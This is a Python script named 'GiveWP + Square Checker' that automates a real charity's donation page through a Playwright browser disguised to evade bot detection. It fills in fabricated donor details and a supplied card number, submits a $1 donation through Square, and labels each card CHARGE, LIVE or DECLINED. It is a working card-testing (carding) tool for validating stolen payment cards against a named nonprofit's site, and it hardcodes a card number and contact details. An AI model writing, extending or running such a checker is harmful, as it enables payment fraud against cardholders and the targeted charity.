#!/usr/bin/env python3
# ============================================================
#  main_givewp.py — GiveWP + Square Checker (final + frequency fix)
# ============================================================

import asyncio
import os
import re
import sys
import time

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

TEST_CARD = "4272990000864939|07|31|980"
DEFAULT_URL = "https://www.andrewscenter.com/donate/"


class GiveWPSquareChecker:
    def __init__(self, target_url, timeout=180, headless=True,
                 user_agent=None, proxy=None, debug=True):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.proxy = proxy
        self.debug = debug
        self.ua = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36"
        )

    def _log(self, msg):
        if self.debug:
            print(f"[GW] {msg}", flush=True)

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="wafabro657@gmail.com",
                             first_name="Brop", last_name="Wafa",
                             address1="W23 W 236th Ave",
                             address2="Kensington Gardens",
                             city="Schneider", state="CA", zip_code="90011",
                             amount="1"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR",
                    "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}/{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        async with async_playwright() as pw:
            if ws_endpoint:
                self._log(f"connecting to remote browser: {ws_endpoint[:60]}")
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                launch_args = [
                    "--no-sandbox", "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage", "--disable-gpu",
                    "--disable-software-rasterizer", "--disable-extensions",
                    "--single-process", "--no-zygote",
                    "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ]
                launch_kwargs = {"headless": self.headless, "args": launch_args}
                if self.proxy:
                    launch_kwargs["proxy"] = {"server": self.proxy}
                browser = await pw.chromium.launch(**launch_kwargs)

            try:
                ctx = await browser.new_context(
                    user_agent=self.ua,
                    viewport={"width": 540, "height": 1170},
                    locale="en-US",
                    timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)

                page = await ctx.new_page()
                captured = {"nonce": None}
                response_data = {"checkout_response": None, "errors": []}
                request_data = {"post_fields": {}}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m:
                                    captured["nonce"] = m.group(1)
                        except Exception:
                            pass
                    # debug: اطبع الحقول المهمة من POST donate
                    if "givewp-route=donate" in req.url:
                        self._log(f"[REQ] POST {req.url[:100]}")
                        try:
                            post = req.post_data
                            if post:
                                for field in ['donationType', 'subscriptionPeriod',
                                              'subscriptionFrequency', 'subscriptionInstallments',
                                              'gatewayId', 'amount', 'formId']:
                                    m = re.search(rf'name="{field}"\r\n\r\n([^\r\n]+)', post)
                                    if m:
                                        request_data["post_fields"][field] = m.group(1)
                                        self._log(f"[REQ] {field} = {m.group(1)}")
                        except Exception as e:
                            self._log(f"[REQ] parse error: {e}")

                async def on_response(resp):
                    try:
                        url = resp.url
                        if "givewp-route=donate" in url:
                            body = await resp.text()
                            response_data["checkout_response"] = body
                            self._log(f"[API] donate response captured ({len(body)} chars)")
                            self._log(f"[API] body: {body[:1500]}")
                    except Exception:
                        pass

                page.on("request", on_request)
                page.on("response", on_response)

                self._log(f"navigating → {self.target_url}")
                await page.goto(self.target_url,
                                wait_until="domcontentloaded",
                                timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)

                # ---- find GiveWP iframe ----
                give_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = (f.url or "")
                        if "givewp-route=donation-form-view" in fu:
                            give_frame = f
                            break
                    if give_frame:
                        break
                    await page.wait_for_timeout(500)

                if not give_frame:
                    return {"ok": False, "status": "ERROR",
                            "message": "GiveWP iframe not found"}

                self._log(f"GiveWP iframe: {give_frame.url[:80]}")

                # ============================================
                # PRE-STEP: ensure One Time frequency
                # ============================================
                self._log("=== PRE-STEP: ensure One Time ===")

                # click "One Time" in UI
                for sel in [
                    'label:has-text("One Time")',
                    'button:has-text("One Time")',
                    '[data-value="one-time"]',
                    'li:has-text("One Time")',
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count():
                            await loc.click(timeout=5000)
                            self._log(f"One Time clicked via {sel}")
                            break
                    except Exception:
                        continue

                await give_frame.wait_for_timeout(1000)

                # force subscriptionPeriod_0 checked via JS
                try:
                    await give_frame.evaluate("""
                        () => {
                            const el = document.getElementById('subscriptionPeriod_0');
                            if (el && !el.checked) {
                                el.checked = true;
                                el.dispatchEvent(new Event('change', {bubbles: true}));
                                el.dispatchEvent(new Event('click', {bubbles: true}));
                            }
                        }
                    """)
                    self._log("subscriptionPeriod_0 checked via JS")
                except Exception as e:
                    self._log(f"subscriptionPeriod error: {e}")

                # force donationType = single
                try:
                    await give_frame.evaluate("""
                        () => {
                            const el = document.querySelector('input[name="donationType"]');
                            if (el) {
                                el.value = 'single';
                                el.dispatchEvent(new Event('change', {bubbles: true}));
                            }
                        }
                    """)
                    self._log("donationType set to single")
                except Exception as e:
                    self._log(f"donationType error: {e}")

                await give_frame.wait_for_timeout(1000)

                # ============================================
                # STEP 0: amount + Donate now
                # ============================================
                self._log("=== STEP 0: amount ===")

                amount_filled = False
                for sel in [
                    'input#amount-custom',
                    'input[placeholder*="custom amount" i]',
                    'input[placeholder*="amount" i]',
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count():
                            await loc.scroll_into_view_if_needed()
                            await loc.fill(amount)
                            amount_filled = True
                            self._log(f"amount filled via {sel}")
                            break
                    except Exception:
                        continue

                await give_frame.wait_for_timeout(1000)

                self._log("clicking Donate now (step 0 → step 1)")
                for sel in [
                    'button[type="submit"]:has-text("Donate now")',
                    'button:has-text("Donate now")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count():
                            await btn.click(timeout=10000)
                            self._log(f"clicked via {sel}")
                            break
                    except Exception:
                        continue

                try:
                    await give_frame.wait_for_selector('input[name="firstName"]',
                                                        state="visible",
                                                        timeout=15000)
                    self._log("step 1 loaded")
                except Exception:
                    self._log("step 1 did not load")
                await give_frame.wait_for_timeout(2000)

                # ============================================
                # STEP 1: personal info + Continue
                # ============================================
                self._log("=== STEP 1: personal info ===")

                for sel, val, label in [
                    ('input[name="firstName"]', first_name, "firstName"),
                    ('input[name="lastName"]', last_name, "lastName"),
                    ('input[name="email"]', email, "email"),
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count():
                            await loc.fill(val)
                            self._log(f"{label} filled")
                    except Exception as e:
                        self._log(f"{label} error: {e}")

                await give_frame.wait_for_timeout(1500)

                self._log("clicking Continue (step 1 → step 2)")
                for sel in [
                    'button[type="submit"]:has-text("Continue")',
                    'button:has-text("Continue")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count():
                            await btn.click(timeout=10000)
                            self._log(f"clicked via {sel}")
                            break
                    except Exception:
                        continue

                try:
                    await give_frame.wait_for_selector('input[name="address1"]',
                                                        state="visible",
                                                        timeout=15000)
                    self._log("step 2 loaded")
                except Exception:
                    self._log("step 2 did not load")
                await give_frame.wait_for_timeout(2000)

                # ============================================
                # STEP 2: address + state + gateway + card
                # ============================================
                self._log("=== STEP 2: address ===")

                # country
                try:
                    await give_frame.select_option('select[name="country"]', "US", timeout=5000)
                    self._log("country set to US")
                except Exception:
                    self._log("country not found")

                await give_frame.wait_for_timeout(500)

                # address fields
                for sel, val, label in [
                    ('input[name="address1"]', address1, "address1"),
                    ('input[name="address2"]', address2, "address2"),
                    ('input[name="city"]', city, "city"),
                    ('input[name="zip"]', zip_code, "zip"),
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count():
                            await loc.fill(val)
                            self._log(f"{label} filled")
                    except Exception as e:
                        self._log(f"{label} error: {e}")

                await give_frame.wait_for_timeout(500)

                # state (multiple attempts)
                self._log("setting state...")
                state_set = False

                try:
                    await give_frame.select_option('select[name="state"]', state, timeout=3000)
                    state_set = True
                    self._log("state set via select[name='state']")
                except Exception:
                    pass

                if not state_set:
                    try:
                        loc = give_frame.locator('select[id*="state" i]').first
                        if await loc.count():
                            await loc.select_option(state, timeout=3000)
                            state_set = True
                            self._log("state set via select[id*='state']")
                    except Exception:
                        pass

                if not state_set:
                    try:
                        state_selects = give_frame.locator('select')
                        count = await state_selects.count()
                        for i in range(count):
                            sel_loc = state_selects.nth(i)
                            nm = await sel_loc.get_attribute("name")
                            sid = await sel_loc.get_attribute("id")
                            if nm == "country":
                                continue
                            try:
                                await sel_loc.select_option(state, timeout=2000)
                                state_set = True
                                self._log(f"state set via select #{i} (name={nm}, id={sid})")
                                break
                            except Exception:
                                try:
                                    await sel_loc.select_option(label=state, timeout=2000)
                                    state_set = True
                                    self._log(f"state set via label #{i}")
                                    break
                                except Exception:
                                    pass
                    except Exception as e:
                        self._log(f"state try error: {e}")

                await give_frame.wait_for_timeout(1000)

                # debug: select values
                try:
                    select_values = await give_frame.evaluate("""
                        () => {
                            const out = [];
                            document.querySelectorAll('select').forEach(el => {
                                out.push({
                                    name: el.name, id: el.id,
                                    value: el.value,
                                    selectedText: el.options[el.selectedIndex]?.text || ''
                                });
                            });
                            return out;
                        }
                    """)
                    self._log(f"select values: {select_values}")
                except Exception as e:
                    self._log(f"debug error: {e}")

                # gateway = square
                self._log("selecting credit card gateway")
                gateway_selected = False
                for sel in [
                    'input#square',
                    'input[value="square"]',
                    'input#credit-card',
                    'input[value="credit-card"]',
                ]:
                    try:
                        await give_frame.check(sel, timeout=5000)
                        gateway_selected = True
                        self._log(f"gateway selected via {sel}")
                        break
                    except Exception:
                        continue

                if not gateway_selected:
                    for sel in [
                        'label:has-text("Donate with Credit Card")',
                        'label:has-text("Credit Card")',
                    ]:
                        try:
                            loc = give_frame.locator(sel).first
                            if await loc.count():
                                await loc.click(timeout=5000)
                                gateway_selected = True
                                self._log(f"gateway clicked via {sel}")
                                break
                        except Exception:
                            continue

                await give_frame.wait_for_timeout(3000)

                # ============================================
                # card iframe
                # ============================================
                self._log("=== finding card iframe ===")

                card_frame = None
                for _ in range(30):
                    for f in give_frame.child_frames:
                        fu = (f.url or "")
                        nm = (f.name or "")
                        if "single-card-" in nm or "single-card-element" in fu:
                            card_frame = f
                            break
                    if card_frame:
                        break
                    await give_frame.wait_for_timeout(500)

                if not card_frame:
                    child_info = [(f.name or '', f.url[:80]) for f in give_frame.child_frames]
                    self._log(f"child frames: {child_info}")
                    return {"ok": False, "status": "ERROR",
                            "message": "Square card iframe not found"}

                self._log(f"card iframe: {card_frame.name or card_frame.url[:60]}")

                async def try_fill(selectors, value, label):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count():
                                await loc.fill(value)
                                await card_frame.wait_for_timeout(150)
                                self._log(f"{label} filled")
                                return True
                        except Exception:
                            continue
                    return False

                if not await try_fill([
                    '#cardNumber', 'input[name="cardNumber"]',
                    'input[autocomplete="cc-number"]'
                ], card_number, "card"):
                    return {"ok": False, "status": "ERROR",
                            "message": "card number field not found"}

                if not await try_fill([
                    '#expirationDate', 'input[name="expirationDate"]',
                    'input[name="expiry"]', 'input[autocomplete="cc-exp"]'
                ], exp_str, "expiry"):
                    return {"ok": False, "status": "ERROR",
                            "message": "expiry field not found"}

                if not await try_fill([
                    '#cvv', 'input[name="cvv"]', 'input[name="cvc"]',
                    'input[autocomplete="cc-csc"]'
                ], cvv, "cvv"):
                    return {"ok": False, "status": "ERROR",
                            "message": "cvv field not found"}

                await give_frame.wait_for_timeout(2000)

                # ============================================
                # final submit
                # ============================================
                self._log("=== FINAL SUBMIT ===")

                submitted = False
                for sel in [
                    'button[type="submit"]:has-text("Donate now")',
                    'button[type="submit"]',
                    'button:has-text("Donate now")',
                    'button:has-text("Pay")',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count():
                            await btn.click(timeout=10000)
                            submitted = True
                            self._log(f"submitted via {sel}")
                            break
                    except Exception:
                        continue

                if not submitted:
                    return {"ok": False, "status": "ERROR",
                            "message": "submit button not found"}

                # wait for response
                for i in range(60):
                    await page.wait_for_timeout(1000)
                    if response_data["checkout_response"]:
                        self._log("donate response captured")
                        break
                    if captured["nonce"] and i > 20:
                        break

                # log post fields
                if request_data["post_fields"]:
                    self._log(f"[REQ] POST fields: {request_data['post_fields']}")

                # ============================================
                # classify
                # ============================================
                if response_data["checkout_response"]:
                    try:
                        import json as _json
                        j = _json.loads(response_data["checkout_response"])
                        success = j.get("success", False)
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})

                        if success:
                            return {
                                "ok": True, "status": "CHARGE",
                                "message": "CHARGE 1.00$",
                                "error_code": None,
                                "nonce": captured["nonce"],
                                "post_fields": request_data["post_fields"],
                            }

                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                inner_match = re.search(r"'([A-Z_]+)'", msg)
                                inner_code = inner_match.group(1) if inner_match else code

                                if inner_code == "INSUFFICIENT_FUNDS":
                                    return {
                                        "ok": True, "status": "LIVE",
                                        "message": "INSUFFICIENT_FUNDS",
                                        "error_code": inner_code,
                                        "detail": msg,
                                        "nonce": captured["nonce"],
                                        "post_fields": request_data["post_fields"],
                                    }

                                return {
                                    "ok": False, "status": "DECLINED",
                                    "message": inner_code,
                                    "error_code": inner_code,
                                    "detail": msg,
                                    "nonce": captured["nonce"],
                                    "post_fields": request_data["post_fields"],
                                }

                        return {
                            "ok": False, "status": "DECLINED",
                            "message": str(data)[:200],
                            "nonce": captured["nonce"],
                            "post_fields": request_data["post_fields"],
                        }
                    except Exception as e:
                        self._log(f"parse error: {e}")

                return {"ok": False, "status": "DECLINED",
                        "message": "no response captured",
                        "nonce": captured["nonce"],
                        "post_fields": request_data["post_fields"]}

            finally:
                await browser.close()

    def check_card(self, ccx, **kwargs):
        t0 = time.time()

        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR",
                    "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}

        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR",
                    "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        card_number, exp_month, exp_year, cvv = (p.strip() for p in parts[:4])

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(
                self._submit_async(card_number, exp_month, exp_year, cvv, **kwargs)
            )
            loop.close()
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}",
                    "card": ccx, "elapsed": round(time.time() - t0, 2)}

        result["card"] = ccx
        result["elapsed"] = round(time.time() - t0, 2)
        return result


def main():
    url = (sys.argv[1] if len(sys.argv) > 1 else "").strip() \
          or os.environ.get("TARGET_URL", "").strip() \
          or DEFAULT_URL
    card = (sys.argv[2] if len(sys.argv) > 2 else "").strip() \
           or os.environ.get("CARD", "").strip() \
           or TEST_CARD

    if not url.startswith(("http://", "https://")):
        print(f"Invalid URL: {url}")
        sys.exit(1)

    print(f"Checking: {url}")
    print(f"Card:     {card}")
    print("-" * 60)

    gw = GiveWPSquareChecker(url, debug=True, headless=True)
    result = gw.check_card(card)

    print("-" * 60)
    print(f"Status:   {result.get('status')}")
    print(f"Code:     {result.get('error_code') or '—'}")
    print(f"Message:  {result.get('message')}")
    if result.get('detail'):
        print(f"Detail:   {result.get('detail')}")
    print(f"Nonce:    {result.get('nonce') or '—'}")
    print(f"Time:     {result.get('elapsed')}s")
    if result.get('post_fields'):
        print(f"POST fields: {result.get('post_fields')}")


if __name__ == "__main__":
    main()
